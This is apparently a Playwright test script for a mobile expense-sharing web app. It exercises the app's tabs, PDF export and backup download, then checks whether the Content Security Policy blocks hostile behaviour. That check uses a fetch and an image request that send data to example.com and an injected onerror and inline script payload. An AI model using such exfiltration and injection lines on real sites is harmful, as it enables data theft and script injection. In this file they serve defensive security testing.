from playwright.sync_api import sync_playwright
from common import *
with sync_playwright() as p:
    b=p.chromium.launch(); c=b.new_context(viewport={"width":390,"height":844},has_touch=True,accept_downloads=True); g=c.new_page(); v=[]; er=[]
    g.on("console",lambda m:v.append(m.text[:170]) if "Content Security" in m.text or "Refused" in m.text else None); g.on("pageerror",lambda e:er.append(str(e)))
    w=lambda n=500:g.wait_for_timeout(n); U=SITE
    g.goto(U); w(); g.evaluate("S=sample();S.sample=false;S.people[0].name='kv';save();go()")
    for t in("exp","split","lent","more","cats","friends","home"): g.evaluate("t=>A.tab({id:t})",t); w(100)
    g.evaluate("A.lendGroup({id:'g2'})"); w(); g.tap("[data-act=share]"); w(); g.tap("[data-s=pdf]"); w(2500); print("pdf window:",g.locator("dialog").count(), "pictures ok:",g.evaluate("[...document.querySelectorAll('dialog img,dialog canvas')].every(i=>i.tagName=='CANVAS'||i.naturalWidth>0)"))
    for q in g.locator("dialog button").all():
        if "ave" in q.inner_text():
            with g.expect_download() as d: q.tap()
            print("saved",d.value.suggested_filename); break
    g.reload(); w(); g.evaluate("ui.tab='more';go()"); 
    with g.expect_download() as d: g.tap("[data-act=backup]")
    print("saved",d.value.suggested_filename,"font",g.evaluate("document.fonts.check('700 16px Manrope')"),"sw",g.evaluate("navigator.serviceWorker.getRegistration().then(r=>!!r)")); print("refused during normal use:",v,"ERR",er); v.clear()
    # now behave like bad code
    print("send elsewhere:",g.evaluate("fetch('https://example.com/?x='+localStorage.length).then(()=>'SENT',()=>'blocked')"),"| image:",g.evaluate("new Promise(r=>{const i=new Image;i.onload=()=>r('SENT');i.onerror=()=>r('blocked');i.src='https://example.com/a.png?d=1'})"))
    g.evaluate("document.body.insertAdjacentHTML('beforeend','<img src=x onerror=\"window.PWN=1\">');const s=document.createElement('script');s.textContent='window.PWN2=1';document.body.append(s)"); w(); print("injected code ran:",g.evaluate("!!(window.PWN||window.PWN2)"),"refusals:",len(v))
    v.clear(); g.goto(U+"about/"); w(); g.fill("#amt","60"); g.press("#amt","Enter"); print("about:",g.inner_text("#out").replace("\n"," "),v,g.url)
